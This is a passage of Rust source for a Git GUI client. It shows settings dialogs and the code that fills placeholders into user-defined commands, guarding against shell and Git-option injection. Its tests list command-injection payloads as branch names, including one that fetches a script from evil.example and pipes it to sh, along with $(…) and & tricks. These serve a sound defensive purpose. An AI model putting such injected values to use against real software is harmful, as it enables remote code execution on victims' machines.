                cfg(&["config", "--local", "commit.template", d.template.trim()]);
            }
            self.repo_cfg.insert(p.display().to_string(), d.s.clone());
            if let Some(t) = self.tabs.iter_mut().find(|t| t.path == p) {
                t.set_tab_width(d.s.tab_width);
            }
            self.apply_repo_view();
            self.toast = Some((tr("Repository settings saved.", "Repository-Einstellungen gespeichert.").into(), ctx.input(|i| i.time)));
            self.save();
            return;
        }
        if open && !ctx.input(|i| i.key_pressed(egui::Key::Escape)) {
            self.repo_dialog = Some(d);
        }
    }

    /// Applies the diff font size (each tab keeps its repository's tab width for loading its
    /// diffs, see `Repo::set_tab_width`).
    pub(super) fn apply_repo_view(&self) {
        set_diff_view(self.p.diff_font);
    }

    // ------------------------------------------------------------------ custom commands

    /// Custom commands for a target (0 repository, 1 commit, 2 branch): global then repository.
    pub(super) fn customs_for(&self, target: u8) -> Vec<(usize, CustomCmd)> {
        let mut all: Vec<CustomCmd> = self.custom_cmds.clone();
        all.extend(self.repo_settings().custom);
        all.into_iter().enumerate().filter(|(_, c)| c.target == target).collect()
    }

    pub(super) fn all_customs(&self) -> Vec<CustomCmd> {
        let mut all: Vec<CustomCmd> = self.custom_cmds.clone();
        all.extend(self.repo_settings().custom);
        all
    }

    /// Fills in a custom command's placeholders, once, and runs it, or first shows exactly what
    /// will run when it asks before running. When it must not run (see `custom_run`), Activity
    /// says why.
    pub(super) fn run_custom(&mut self, i: usize, ctx_ref: String, ctx: &egui::Context) {
        let Some(cc) = self.all_customs().get(i).cloned() else { return };
        let Some(r) = self.tabs.get(self.active) else { return };
        let sha = r.selected.and_then(|s| r.commits.get(s)).map(|c| c.sha.clone()).unwrap_or_default();
        let file = r.sel_file.as_ref().map(|f| f.0.clone()).unwrap_or_default();
        let is_sha = ctx_ref.len() >= 7 && ctx_ref.chars().all(|c| c.is_ascii_hexdigit());
        let values = [
            ("repo", r.path.display().to_string()),
            ("branch", r.head.clone()),
            ("ref", if ctx_ref.is_empty() { r.head.clone() } else { ctx_ref.clone() }),
            ("sha", if is_sha { ctx_ref } else { sha }),
            ("file", file),
        ];
        match custom_run(&cc, &values, r.path.clone(), cfg!(windows)) {
            Ok(run) if cc.confirm => self.custom_pending = Some(run),
            Ok(run) => {
                self.spawn(run.job(), ctx);
            }
            Err(why) => {
                self.spawn_task(cc.name.clone(), cc.command.trim().to_string(), ctx, move |log, _| {
                    log(&why);
                    1
                });
            }
        }
    }

    fn custom_confirm(&mut self, ctx: &egui::Context) {
        let Some(run) = self.custom_pending.take() else { return };
        let mut keep = true;
        let mut go = false;
        egui::Window::new(&run.name).id(Id::unique("custom_confirm")).collapsible(false).resizable(false).pivot(Align2::CENTER_CENTER).default_pos(ctx.content_rect().center()).show(ctx, |ui| {
            ui.label(tr("Run this command?", "Diesen Befehl ausführen?"));
            ui.label(RichText::new(&run.line).monospace().size(12.0).color(theme::TEXT_DIM()));
            if !run.values.is_empty() {
                egui::Grid::new("custom_confirm_values").num_columns(2).spacing([10.0, 2.0]).show(ui, |ui| {
                    for (name, value) in &run.values {
                        ui.label(RichText::new(format!("${{{name}}}")).monospace().size(12.0).color(theme::TEXT_FAINT()));
                        if value.is_empty() {
                            ui.label(RichText::new(tr("(empty)", "(leer)")).size(12.0).color(theme::TEXT_FAINT()));
                        } else {
                            ui.label(RichText::new(value).monospace().size(12.0));
                        }
                        ui.end_row();
                    }
                });
            }
            let dir = run.cwd.display();
            ui.label(RichText::new(trs(format!("Runs in {dir}"), format!("Läuft in {dir}"))).size(11.5).color(theme::TEXT_FAINT()));
            ui.horizontal(|ui| {
                if ui.button(tr("Run", "Ausführen")).clicked() {
                    go = true;
                }
                if ui.button(tr("Cancel", "Abbrechen")).clicked() {
                    keep = false;
                }
            });
        });
        if go {
            self.spawn(run.job(), ctx);
        } else if keep && !ctx.input(|i| i.key_pressed(egui::Key::Escape)) {
            self.custom_pending = Some(run);
        }
    }

    // ------------------------------------------------------------------ shortcuts & about

    fn shortcuts_window(&mut self, ctx: &egui::Context) {
        if !self.show_shortcuts {
            return;
        }
        let mut open = true;
        egui::Window::new(RichText::new(tr("Keyboard Shortcuts", "Tastenkürzel")).font(FontId::new(14.5, theme::semibold()))).id(Id::unique("shortcuts")).open(&mut open).collapsible(false).resizable(false).default_width(460.0).show(ctx, |ui| {
            egui::Grid::new("sc_grid").num_columns(2).striped(true).spacing([24.0, 4.0]).show(ui, |ui| {
                for (k, en, de) in SHORTCUTS {
                    ui.label(RichText::new(keys(k)).monospace().size(12.0));
                    ui.label(tr(en, de));
                    ui.end_row();
                }
            });
        });
        self.show_shortcuts = open;
    }

    fn about_window(&mut self, ctx: &egui::Context) {
        if !self.show_about {
            return;
        }
        let mut open = true;
        let mut open_updates = false;
        // Asked once, not in every frame (each git start costs tens of milliseconds).
        static GIT_VERSION: std::sync::OnceLock<String> = std::sync::OnceLock::new();
        let git = GIT_VERSION.get_or_init(|| crate::git::run(std::path::Path::new("."), &["--version"]).stdout.trim().to_string());
        egui::Window::new(tr("About YAGUI", "Über YAGUI")).id(Id::unique("about")).open(&mut open).collapsible(false).resizable(false).pivot(Align2::CENTER_CENTER).default_pos(ctx.content_rect().center()).show(ctx, |ui| {
            ui.vertical_centered(|ui| {
                let tex_id = Id::unique("about_icon_tex");
                let tex = match ui.ctx().data(|d| d.get_temp::<egui::TextureHandle>(tex_id)) {
                    Some(t) => t,
                    None => {
                        let t = ui.ctx().load_texture("about_icon", egui::ColorImage::from_rgba_unmultiplied([96, 96], &crate::appicon::icon_pixels(96)), egui::TextureOptions::LINEAR);
                        ui.ctx().data_mut(|d| d.insert_temp(tex_id, t.clone()));
                        t
                    }
                };
                ui.image((tex.id(), Vec2::splat(72.0)));
                ui.label(RichText::new("YAGUI").font(FontId::new(22.0, theme::semibold())));
                ui.label(RichText::new("Yet Another Git User Interface").size(13.0).color(theme::TEXT_DIM()));
                ui.label(RichText::new(format!("{} {}", tr("Version", "Version"), crate::version::VERSION)).color(theme::TEXT_DIM()));
                ui.label(RichText::new(format!("{} {} · {} · {}", tr("Commit", "Commit"), crate::version::COMMIT, crate::version::COMMIT_DATE, crate::version::platform())).size(11.5).color(theme::TEXT_FAINT()));
                ui.label(RichText::new(tr("A friendly Git client that shows every command it runs.", "Ein freundlicher Git-Client, der jeden ausgeführten Befehl zeigt.")).size(12.5));
                ui.label(RichText::new(git.as_str()).size(11.5).color(theme::TEXT_FAINT()));
                if let Some((gpu, software)) = GPU.get() {
                    ui.label(RichText::new(trs(format!("Graphics: {gpu}"), format!("Grafik: {gpu}"))).size(11.5).color(theme::TEXT_FAINT()));
                    if *software {
                        ui.label(RichText::new(tr(
                            "Drawn in software (no suitable graphics driver): YAGUI may feel slow. Installing the graphics driver of the computer's maker helps.",
                            "Wird per Software gezeichnet (kein passender Grafiktreiber): YAGUI kann träge wirken. Der Grafiktreiber des Herstellers hilft.",
                        )).size(11.5).color(theme::ORANGE()));
                    }
                }
                ui.add_space(6.0);
                if ui.link(RichText::new(REPO_URL).size(12.0)).on_hover_text(tr("Source code on GitHub", "Quellcode auf GitHub")).clicked() {
                    super::auth::open_url(REPO_URL);
                }
                ui.add_space(4.0);
                if ui.button(tr("Check for Updates…", "Nach Updates suchen…")).clicked() {
                    open_updates = true;
                }
            });
        });
        self.show_about = open;
        if open_updates {
            self.upd.open = true;
            self.check_updates(false, ctx);
        }
    }
}

/// Where YAGUI's source code lives.
pub const REPO_URL: &str = "https://github.com/rkaradas/YAGUI";

/// The graphics adapter the window is drawn with ("name (backend, kind)") and whether it is a
/// software renderer (WARP/llvmpipe: every frame then costs CPU time). Set once at start.
pub static GPU: std::sync::OnceLock<(String, bool)> = std::sync::OnceLock::new();

pub const SHORTCUTS: &[(&str, &str, &str)] = &[
    ("Ctrl+T", "New tab (Repository Manager)", "Neuer Tab (Repository Manager)"),
    ("Ctrl+O", "Open repository", "Repository öffnen"),
    ("Ctrl+W", "Close tab", "Tab schließen"),
    ("Ctrl+Shift+T", "Restore closed tab", "Geschlossenen Tab wiederherstellen"),
    ("Ctrl+Tab / Ctrl+Shift+Tab", "Next / previous tab", "Nächster / vorheriger Tab"),
    ("Ctrl+P", "Quick Launch (repositories and commands)", "Schnellstart (Repositories und Befehle)"),
    ("Ctrl+Shift+P", "Find a command", "Befehl suchen"),
    ("Ctrl+1 / Ctrl+2", "Local changes / all commits", "Lokale Änderungen / alle Commits"),
    ("Ctrl+H", "Show HEAD", "HEAD zeigen"),
    ("Ctrl+Shift+L", "Fetch", "Fetch"),
    ("Ctrl+Shift+U", "Push", "Push"),
    ("Ctrl+Shift+S", "Save stash", "Stash speichern"),
    ("Ctrl+Shift+B", "New branch", "Neuer Branch"),
    ("Ctrl+Enter", "Commit (in the message box)", "Committen (im Beschreibungsfeld)"),
    ("Ctrl+Alt+T", "Open in console", "In Konsole öffnen"),
    ("Ctrl+Alt+O", "Open in file explorer", "Im Datei-Explorer öffnen"),
    ("Ctrl+,", "Preferences", "Einstellungen"),
    ("Ctrl++ / Ctrl+- / Ctrl+0", "Zoom in / out / actual size", "Vergrößern / verkleinern / Originalgröße"),
    ("F5", "Refresh", "Neu laden"),
];

fn branch_steps(d: &BranchDialog, has_changes: bool, remote: &str) -> Vec<Vec<String>> {
    let name = d.name.trim().to_string();
    let at = d.at.trim().to_string();
    if d.tag {
        let mut t = vec!["tag".to_string()];
        if !d.message.trim().is_empty() {
            t.extend(["-a".into(), name.clone(), "-m".into(), d.message.trim().to_string()]);
        } else {
            t.push(name.clone());
        }
        t.push(at);
        let mut v = vec![t];
        if d.push {
            v.push(vec!["push".into(), remote.into(), format!("refs/tags/{name}")]);
        }
        return v;
    }
    if !d.checkout {
        return vec![vec!["branch".into(), name, at]];
    }
    match (has_changes, d.local) {
        (true, 1) => vec![
            vec!["stash".into(), "push".into(), "--include-untracked".into(), "-m".into(), format!("YAGUI: before switching to {name}")],
            vec!["switch".into(), "-c".into(), name, at],
            vec!["stash".into(), "pop".into()],
        ],
        (true, 2) => vec![vec!["switch".into(), "--discard-changes".into(), "-c".into(), name, at]],
        _ => vec![vec!["switch".into(), "-c".into(), name, at]],
    }
}

/// The list + form editor for custom commands (preferences and repository settings).
pub fn custom_cmds_editor(ui: &mut egui::Ui, list: &mut Vec<CustomCmd>, sel: &mut usize, salt: &str) {
    ui.label(RichText::new(tr("Your own commands, shown in the Commands menu and the matching right-click menus.", "Eigene Befehle, im Menü „Befehle“ und in den passenden Rechtsklick-Menüs.")).size(12.0).color(theme::TEXT_DIM()));
    ui.horizontal_top(|ui| {
        ui.vertical(|ui| {
            egui::Frame::new().fill(theme::PANEL_DARK()).stroke(egui::Stroke::new(1.0, theme::LINE())).show(ui, |ui| {
                ui.set_width(160.0);
                ui.set_min_height(170.0);
                for (i, c) in list.iter().enumerate() {
                    if ui.selectable_label(*sel == i, if c.name.is_empty() { tr("(unnamed)", "(ohne Namen)") } else { &c.name }).clicked() {
                        *sel = i;
                    }
                }
            });
            ui.horizontal(|ui| {
                if ui.small_button("+").clicked() {
                    list.push(CustomCmd { name: tr("New command", "Neuer Befehl").into(), command: "git status".into(), target: 0, confirm: false });
                    *sel = list.len() - 1;
                }
                if !list.is_empty() && ui.small_button("−").clicked() {
                    list.remove((*sel).min(list.len() - 1));
                    *sel = 0;
                }
            });
        });
        ui.vertical(|ui| {
            if let Some(c) = list.get_mut(*sel) {
                egui::Grid::new((salt, "cc_form")).num_columns(2).spacing([8.0, 6.0]).show(ui, |ui| {
                    ui.label(tr("Name:", "Name:"));
                    ui.add(egui::TextEdit::singleline(&mut c.name).desired_width(300.0));
                    ui.end_row();
                    ui.label(tr("Target:", "Ziel:"));
                    egui::ComboBox::from_id_salt((salt, "cc_target")).selected_text(match c.target { 1 => tr("Commit", "Commit"), 2 => tr("Branch", "Branch"), _ => tr("Repository", "Repository") }).show_ui(ui, |ui| {
                        ui.selectable_value(&mut c.target, 0, tr("Repository", "Repository"));
                        ui.selectable_value(&mut c.target, 1, tr("Commit", "Commit"));
                        ui.selectable_value(&mut c.target, 2, tr("Branch", "Branch"));
                    });
                    ui.end_row();
                    ui.label(tr("Command:", "Befehl:"));
                    ui.add(egui::TextEdit::multiline(&mut c.command).desired_rows(2).desired_width(300.0).font(egui::TextStyle::Monospace));
                    ui.end_row();
                    ui.label("");
                    ui.label(RichText::new("${repo} ${branch} ${ref} ${sha} ${file}").monospace().size(11.0).color(theme::TEXT_FAINT())).on_hover_text(tr(
                        "Placeholders: repository folder, current branch, clicked branch or commit, selected commit, selected file.\nCommands that start with \"git \" run Git directly, each value as one argument. They do not run when Git would take a value as an option (it starts with - and no -- comes before it) or as a forced update (it starts with +).\nOther commands run in the system shell, and only when every value they use consists of letters, digits, spaces and . _ - / + @ = : , ~ (on Windows also \\) and no word in it starts with - + or @ (on macOS and Linux also ~; cmd.exe also separates words at , and =; not checked for the repository folder). Put a placeholder in quotes when its value can contain spaces. The commands built into cmd.exe (del, dir, type…) read a / in a path as a switch.",
                        "Platzhalter: Repository-Ordner, aktueller Branch, angeklickter Branch oder Commit, gewählter Commit, gewählte Datei.\nBefehle, die mit „git “ beginnen, starten Git direkt, jeder Wert als ein Argument. Sie laufen nicht, wenn Git einen Wert als Option (er beginnt mit - und kein -- steht davor) oder als erzwungene Aktualisierung (er beginnt mit +) lesen würde.\nAndere Befehle laufen in der System-Shell, und nur, wenn jeder verwendete Wert aus Buchstaben, Ziffern, Leerzeichen und . _ - / + @ = : , ~ (unter Windows auch \\) besteht und kein Wort darin mit - + oder @ beginnt (unter macOS und Linux auch ~; cmd.exe trennt Wörter auch an , und =; beim Repository-Ordner nicht geprüft). Setze einen Platzhalter in Anführungszeichen, wenn sein Wert Leerzeichen enthalten kann. Die in cmd.exe eingebauten Befehle (del, dir, type …) lesen ein / im Pfad als Schalter.",
                    ));
                    ui.end_row();
                    ui.label("");
                    ui.checkbox(&mut c.confirm, tr("Ask before running", "Vor dem Ausführen nachfragen"));
                    ui.end_row();
                });
            } else {
                ui.label(RichText::new(tr("Add a command with +", "Mit + einen Befehl hinzufügen")).color(theme::TEXT_FAINT()));
            }
        });
    });
}

pub type RepoCfg = BTreeMap<String, RepoSettings>;

/// A custom command with its placeholders filled in, once, when it is started: the
/// confirmation shows `line` and `values`, and Run starts exactly this.
#[derive(Clone, Debug, PartialEq)]
pub struct CustomRun {
    /// The command's name (the title in Activity).
    pub name: String,
    pub program: String,
    pub args: Vec<String>,
    /// The filled-in command line, shown before running and in Activity.
    pub line: String,
    /// The placeholders the command uses, in its order, with their values.
    pub values: Vec<(&'static str, String)>,
    /// The repository it runs in.
    pub cwd: PathBuf,
}

impl CustomRun {
    fn job(self) -> JobSpec {
        JobSpec { title: self.name, program: self.program, args: self.args, display: self.line, cwd: Some(self.cwd), stdin: None, env: vec![], changes_repo: true, detached: false, automatic: false }
    }
}

/// A piece of a custom command: text as written, or a placeholder (its index in the values).
enum Part<'a> {
    Text(&'a str),
    Value(usize),
}

/// Cuts a custom command into text and placeholders in one pass from left to right, so a value
/// is never searched for placeholders itself. Other `${…}` stay text.
fn template_parts<'a>(template: &'a str, values: &[(&'static str, String)]) -> Vec<Part<'a>> {
    let mut parts = vec![];
    let (mut text, mut at) = (0, 0);
    while let Some(i) = template[at..].find("${").map(|i| at + i) {
        let rest = &template[i + 2..];
        match values.iter().position(|(name, _)| rest.strip_prefix(name).is_some_and(|r| r.starts_with('}'))) {
            Some(k) => {
                if i > text {
                    parts.push(Part::Text(&template[text..i]));
                }
                parts.push(Part::Value(k));
                at = i + values[k].0.len() + 3;
                text = at;
            }
            None => at = i + 2,
        }
    }
    if text < template.len() {
        parts.push(Part::Text(&template[text..]));
    }
    parts
}

/// The arguments of a `git …` command: split like `catalog::split_args` (spaces separate,
/// "double" or 'single' quotes group) with the values filled in only inside the arguments, so a
/// value stays one argument whatever it contains. An unquoted placeholder with an empty value
/// leaves no argument. With each argument: the value it starts with, if that starts with "-" or
/// "+".
fn git_args(parts: &[Part], values: &[(&'static str, String)]) -> Vec<(String, Option<usize>)> {
    let mut out = Vec::new();
    let mut cur = String::new();
    let mut quote: Option<char> = None;
    let mut has = false;
    let mut lead = None;
    for p in parts {
        let text = match p {
            Part::Text(t) => *t,
            Part::Value(k) => {
                let v = &values[*k].1;
                if cur.is_empty() && v.starts_with(['-', '+']) && lead.is_none() {
                    lead = Some(*k);
                }
                cur.push_str(v);
                continue;
            }
        };
        for ch in text.chars() {
            match quote {
                Some(q) if ch == q => quote = None,
                Some(_) => cur.push(ch),
                None if ch == '"' || ch == '\'' => {
                    quote = Some(ch);
                    has = true;
                }
                None if ch.is_whitespace() => {
                    if has || !cur.is_empty() {
                        out.push((std::mem::take(&mut cur), lead.take()));
                        has = false;
                    }
                }
                None => cur.push(ch),
            }
        }
    }
    if has || !cur.is_empty() {
        out.push((cur, lead));
    }
    out
}

/// Whether a character may be in a value that goes into a command for the system shell. Made of
/// letters and digits of any script, the space and . _ - / + @ = : , ~ only, a value can neither
/// end a quote, start a command of its own or redirect, nor expand a variable or a file pattern,
/// in sh as in cmd.exe (what - + @ ~ mean at the start of a word: `shell_value_problem`).
/// The backslash separates folders on Windows (in ${repo}, for instance) and means nothing to
/// cmd.exe; sh reads it as an escape, so it is not allowed there. The commands built into
/// cmd.exe (del, dir, type…) read a / anywhere in a word as a switch, `del x/s/q` deletes
/// everything below x: ${file} is not safe for them.
fn shell_char_ok(c: char, windows: bool) -> bool {
    c.is_alphanumeric() || " ._-/+@=:,~".contains(c) || (windows && c == '\\')
}

/// Characters a message shows as they are: letters, digits, ASCII signs and the space. Any
/// other one (a control character, a line break, an invisible or look-alike sign) is shown as
/// its code, U+000A.
fn plain(c: char) -> bool {
    c.is_alphanumeric() || c.is_ascii_graphic() || c == ' '
}

fn shown_char(c: char) -> String {
    if plain(c) { c.to_string() } else { format!("U+{:04X}", c as u32) }
}

/// "${file} = value" for a message.
fn shown_value(name: &str, value: &str) -> String {
    let v: String = value.chars().map(|c| if plain(c) { c.to_string() } else { format!("<U+{:04X}>", c as u32) }).collect();
    format!("${{{name}}} = {v}")
}

/// Why a value must not go into a command that runs in the system shell, or None.
fn shell_value_problem(name: &str, value: &str, windows: bool) -> Option<String> {
    let mut bad: Vec<char> = vec![];
    for c in value.chars().filter(|c| !shell_char_ok(*c, windows)) {
        if !bad.contains(&c) {
            bad.push(c);
        }
    }
    if !bad.is_empty() {
        let list = bad.into_iter().map(shown_char).collect::<Vec<_>>().join(" ");
        let ok = if windows { ". _ - / + @ = : , ~ \\" } else { ". _ - / + @ = : , ~" };
        return Some(trs(
            format!("The command did not run: ${{{name}}} contains characters that are not allowed in commands for the system shell: {list}\n{}\nA value may only contain letters, digits, spaces and {ok} so that it cannot run commands of its own.", shown_value(name, value)),
            format!("Der Befehl wurde nicht ausgeführt: ${{{name}}} enthält Zeichen, die in Befehlen für die System-Shell nicht erlaubt sind: {list}\n{}\nEin Wert darf nur Buchstaben, Ziffern, Leerzeichen und {ok} enthalten, damit er keine eigenen Befehle ausführen kann.", shown_value(name, value)),
        ));
    }
    // At the start of a word these are more than text: "-" and "+" start options (vim runs
    // `+command`), "@" names a file of options (gcc, javac, MSVC…), and in sh a "~" stands for
    // a home folder there. Inside a word they are plain (src/routes/+page.svelte, user@host-fix).
    let special = |c: char| "-+@".contains(c) || (!windows && c == '~');
    if let Some(c) = value.chars().next().filter(|&c| special(c)) {
        return Some(word_start_problem(name, value, c, false, windows));
    }
    // Spaces stay allowed (paths have them): an unquoted placeholder splits such a value into
    // several words, cmd.exe also at , and = (its own commands and batch files). As arguments
    // they run nothing, so none of them may start like an option either. Where a placeholder
    // stands for the program, though (`${file}` alone, `F=${file} ./check.sh`), a value with
    // spaces decides which program runs, one in the repository as well
    // (`F=a tools/evil.sh ./check.sh`): such a command must quote the placeholder. ${repo} is
    // the user's own folder ("OneDrive - Contoso"): its words are not checked.
    if name != "repo" {
        let seps: &[char] = if windows { &[' ', ',', '='] } else { &[' '] };
        if let Some(c) = value.split(seps).filter_map(|w| w.chars().next()).find(|&c| special(c)) {
            return Some(word_start_problem(name, value, c, true, windows));
        }
    }
    None
}

/// The message for a value, or a word in it (`word`), that starts with `c`, see
/// `shell_value_problem`.
fn word_start_problem(name: &str, value: &str, c: char, word: bool, windows: bool) -> String {
    let (en, de) = match c {
        '+' => ("could be taken as an option or a command (vim +command)", "könnte als Option oder Befehl gelesen werden (vim +Befehl)"),
        '@' => ("could be taken as a file of options (gcc @file)", "könnte als Datei mit Optionen gelesen werden (gcc @Datei)"),
        '~' => ("would be read as a home folder by the shell", "würde von der Shell als Home-Ordner gelesen"),
        _ => ("could be taken as an option", "könnte als Option gelesen werden"),
    };
    let shown = shown_value(name, value);
    match (word, windows) {
        (false, _) => trs(
            format!("The command did not run: ${{{name}}} starts with \"{c}\" and {en}.\n{shown}"),
            format!("Der Befehl wurde nicht ausgeführt: ${{{name}}} beginnt mit „{c}“ und {de}.\n{shown}"),
        ),
        (true, false) => trs(
            format!("The command did not run: a word in ${{{name}}} starts with \"{c}\" and {en}.\n{shown}"),
            format!("Der Befehl wurde nicht ausgeführt: Ein Wort in ${{{name}}} beginnt mit „{c}“ und {de}.\n{shown}"),
        ),
        (true, true) => trs(
            format!("The command did not run: a word in ${{{name}}} starts with \"{c}\" and {en}. cmd.exe also separates words at commas and =.\n{shown}"),
            format!("Der Befehl wurde nicht ausgeführt: Ein Wort in ${{{name}}} beginnt mit „{c}“ und {de}. cmd.exe trennt Wörter auch an Kommas und =.\n{shown}"),
        ),
    }
}

/// Fills in a custom command with `values` (placeholder name, value) and decides what runs, or
/// says why it does not run.
/// - `git …` runs Git without a shell, each value one argument (`git_args`). An argument that
///   starts with a value starting with "-" would be an option for Git: refused, unless a "--"
///   came before it (after that Git reads only paths). One that starts with a value starting
///   with "+" would force the update in push and fetch (`git push origin ${branch}` on a branch
///   "+main" force-pushes main): refused, also after "--", where push and fetch still read
///   refspecs.
/// - Anything else runs in the system shell as one line (cmd.exe on Windows, sh elsewhere), so
///   each value it uses must be safe there (`shell_value_problem`).
fn custom_run(cc: &CustomCmd, values: &[(&'static str, String)], cwd: PathBuf, windows: bool) -> Result<CustomRun, String> {
    let template = cc.command.trim();
    let git = template.strip_prefix("git ");
    let parts = template_parts(git.unwrap_or(template), values);
    let mut used: Vec<usize> = vec![];
    for p in &parts {
        if let Part::Value(k) = p {
            if !used.contains(k) {
                used.push(*k);
            }
        }
    }
    let (program, args, line) = if git.is_some() {
        let mut args = vec![];
        let mut paths = false;
        for (a, lead) in git_args(&parts, values) {
            if let Some(k) = lead {
                let (name, value) = (values[k].0, &values[k].1);
                if value.starts_with('+') {
                    return Err(trs(
                        format!("The command did not run: ${{{name}}} starts with \"+\" and Git would take it as a forced update (push, fetch). If it is a path, put ./ before it in the command.\n{}", shown_value(name, value)),
                        format!("Der Befehl wurde nicht ausgeführt: ${{{name}}} beginnt mit „+“ und Git würde es als erzwungene Aktualisierung lesen (push, fetch). Ist es ein Pfad, setze im Befehl ./ davor.\n{}", shown_value(name, value)),
                    ));
                }
                if !paths {
                    return Err(trs(
                        format!("The command did not run: ${{{name}}} starts with \"-\" and Git would take it as an option. If it is a path, put -- before it in the command.\n{}", shown_value(name, value)),
                        format!("Der Befehl wurde nicht ausgeführt: ${{{name}}} beginnt mit „-“ und Git würde es als Option lesen. Ist es ein Pfad, setze im Befehl -- davor.\n{}", shown_value(name, value)),
                    ));
                }
            }
            paths |= a == "--";
            args.push(a);
        }
        let line = std::iter::once("git".to_string()).chain(args.iter().map(|a| crate::catalog::quote_for_display(a))).collect::<Vec<_>>().join(" ");
        ("git".to_string(), args, line)
    } else {
        if let Some(e) = used.iter().find_map(|&k| shell_value_problem(values[k].0, &values[k].1, windows)) {
            return Err(e);
        }
        let line: String = parts.iter().map(|p| match p {
            Part::Text(t) => *t,
            Part::Value(k) => values[*k].1.as_str(),
        }).collect();
        if windows {
            // cmd.exe gets the line in quotes, unchanged (see `git::start_job`), takes off just
            // these outer quotes and runs the line as written. Only a line without quotes and
            // without & < > ( ) @ ^ | that has spaces and as a whole names a program (a command
            // that is only C:\Program Files\X\x.exe) keeps them, so that this program runs.
            ("cmd".to_string(), vec!["/C".to_string(), format!("\"{line}\"")], line)
        } else {
            ("sh".to_string(), vec!["-c".to_string(), line.clone()], line)
        }
    };
    let values = used.into_iter().map(|k| (values[k].0, values[k].1.clone())).collect();
    Ok(CustomRun { name: cc.name.clone(), program, args, line, values, cwd })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn issue_rules_link_keys() {
        let rules = vec![IssueRule { name: "Jira".into(), regex: "([A-Z]+-\\d+)".into(), url: "https://x/browse/$1".into() }, IssueRule { name: "GH".into(), regex: "#(\\d+)".into(), url: "https://gh/issues/$1".into() }];
        let l = issue_links(&rules, "Fix ABC-12 and #7, see ABC-12");
        assert_eq!(l, vec![("ABC-12".to_string(), "https://x/browse/ABC-12".to_string()), ("#7".to_string(), "https://gh/issues/7".to_string())]);
    }

    #[test]
    fn branch_steps_stash_and_reapply() {
        let d = BranchDialog { at: "main".into(), name: "feature/x".into(), checkout: true, local: 1, tag: false, message: String::new(), push: false };
        let s = branch_steps(&d, true, "origin");
        assert_eq!(s.len(), 3);
        assert_eq!(s[1], vec!["switch", "-c", "feature/x", "main"]);
        let d = BranchDialog { at: "HEAD".into(), name: "v1".into(), checkout: true, local: 0, tag: true, message: "Release".into(), push: true };
        let s = branch_steps(&d, false, "origin");
        assert_eq!(s, vec![vec!["tag", "-a", "v1", "-m", "Release", "HEAD"], vec!["push", "origin", "refs/tags/v1"]]);
    }

    /// The values of the placeholders as `run_custom` collects them.
    fn vals(repo: &str, branch: &str, rf: &str, sha: &str, file: &str) -> Vec<(&'static str, String)> {
        vec![("repo", repo.into()), ("branch", branch.into()), ("ref", rf.into()), ("sha", sha.into()), ("file", file.into())]
    }

    fn fill(command: &str, values: &[(&'static str, String)], windows: bool) -> Result<CustomRun, String> {
        let cc = CustomCmd { name: "Test".into(), command: command.into(), target: 2, confirm: true };
        custom_run(&cc, values, PathBuf::from("/r"), windows)
    }

    /// `command` with ${ref} = `rf` and ${file} = `file`.
    fn fill_ref(command: &str, rf: &str, file: &str, windows: bool) -> Result<CustomRun, String> {
        fill(command, &vals("/r", "main", rf, "0123abcd", file), windows)
    }

    fn says_not_run(e: &str) -> bool {
        e.contains("did not run") || e.contains("nicht ausgeführt")
    }

    #[test]
    fn custom_command_placeholders_are_filled_in_once() {
        let v = vals("/home/jürgen/repo", "main", "feature/x-1", "0123abcd", "docs/a.md");
        let r = fill("  echo ${repo} ${branch} ${ref} ${sha} ${file} ${HOME} ${ref ", &v, false).unwrap();
        assert_eq!(r.line, "echo /home/jürgen/repo main feature/x-1 0123abcd docs/a.md ${HOME} ${ref");
        assert_eq!(r.values, vals("/home/jürgen/repo", "main", "feature/x-1", "0123abcd", "docs/a.md"));
        // Each used placeholder is listed once, in the order of the command; unused ones not.
        let r = fill_ref("echo ${file} ${ref} ${file}", "main", "a.txt", false).unwrap();
        assert_eq!(r.values, vec![("file", "a.txt".to_string()), ("ref", "main".to_string())]);
        // A value is not searched for placeholders again: a branch named "${file}" stays that.
        let r = fill_ref("git log ${ref} -- ${file}", "${file}", "a.txt", false).unwrap();
        assert_eq!(r.args, ["log", "${file}", "--", "a.txt"]);
        assert_eq!(fill_ref("echo $${ref} ${${ref}} ${ref}${file}", "main", "a", false).unwrap().line, "echo $main ${main} maina");
        // An empty value leaves nothing behind.
        assert_eq!(fill_ref("echo [${file}]", "main", "", false).unwrap().line, "echo []");
    }

    /// Commands that do not start with "git " run in the system shell (cmd.exe, sh). They do
    /// not run when a value they use has a character the shell could read as syntax, and the
    /// message names the placeholder and the characters.
    #[test]
    fn shell_custom_commands_refuse_values_that_could_run_code() {
        for windows in [false, true] {
            for bad in [";", "&", "|", "<", ">", "$", "`", "'", "\"", "(", ")", "{", "}", "[", "]", "*", "?", "!", "%", "^", "#"] {
                let value = format!("x{bad}y");
                let e = fill_ref("open https://ci.example.com/b/${ref}", &value, "", windows).expect_err(&value);
                assert!(e.contains("${ref}") && e.lines().next().unwrap().ends_with(&format!(": {bad}")) && says_not_run(&e), "{value}: {e}");
            }
            // Control characters (newlines included) and other invisible ones are named by
            // their code.
            for (bad, code) in [("\n", "U+000A"), ("\r", "U+000D"), ("\t", "U+0009"), ("\0", "U+0000"), ("\u{1b}", "U+001B"), ("\u{7f}", "U+007F"), ("\u{85}", "U+0085"), ("\u{a0}", "U+00A0"), ("\u{2028}", "U+2028"), ("\u{202e}", "U+202E")] {
                let value = format!("a{bad}b.txt");
                let e = fill_ref("code ${file}", "main", &value, windows).expect_err(code);
                assert!(e.lines().next().unwrap().ends_with(&format!(": {code}")) && e.contains(&format!("${{file}} = a<{code}>b.txt")) && !e.contains(&value) && says_not_run(&e), "{code}: {e}");
            }
            // Valid branch names that would run code or change the line, from ${ref} and ${branch}.
            for value in ["x;curl${IFS}-fsS${IFS}evil.example|sh", "$(sh${IFS}evil.sh)'$(sh${IFS}evil.sh)'", "x`sh${IFS}evil.sh`", "$(id>/tmp/pwned)", "x&calc", "x\"&evil&\"", "x%USERPROFILE%", "x!y", "x<y>z", "x(y)"] {
                assert!(fill_ref("echo \"${ref}\"", value, "", windows).is_err(), "{value}");
                assert!(fill("echo ${branch}", &vals("/r", value, "main", "", ""), windows).is_err(), "{value}");
            }
            // Several characters: each named once, in order.
            let e = fill_ref("echo ${ref}", "a;b|c;d", "", windows).unwrap_err();
            assert!(e.lines().next().unwrap().ends_with(": ; |"), "{e}");
            // A placeholder the command does not use does not stop it.
            assert!(fill_ref("echo ${ref}", "main", "a;b.txt", windows).is_ok());
        }
        // The backslash escapes in sh; on Windows it only separates folders.
